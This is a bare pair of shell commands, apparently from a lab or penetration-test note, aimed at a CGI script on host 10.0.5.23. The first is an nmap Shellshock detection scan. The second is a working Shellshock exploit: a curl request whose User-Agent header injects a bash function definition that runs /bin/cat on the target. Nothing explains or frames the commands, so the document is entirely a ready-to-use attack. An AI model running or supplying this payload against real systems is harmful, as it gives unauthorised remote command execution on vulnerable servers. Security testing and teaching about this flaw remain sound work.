```sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status 10.0.5.23```

```curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/redhat-release' bash -s :'' http://10.0.5.23/cgi-bin/status```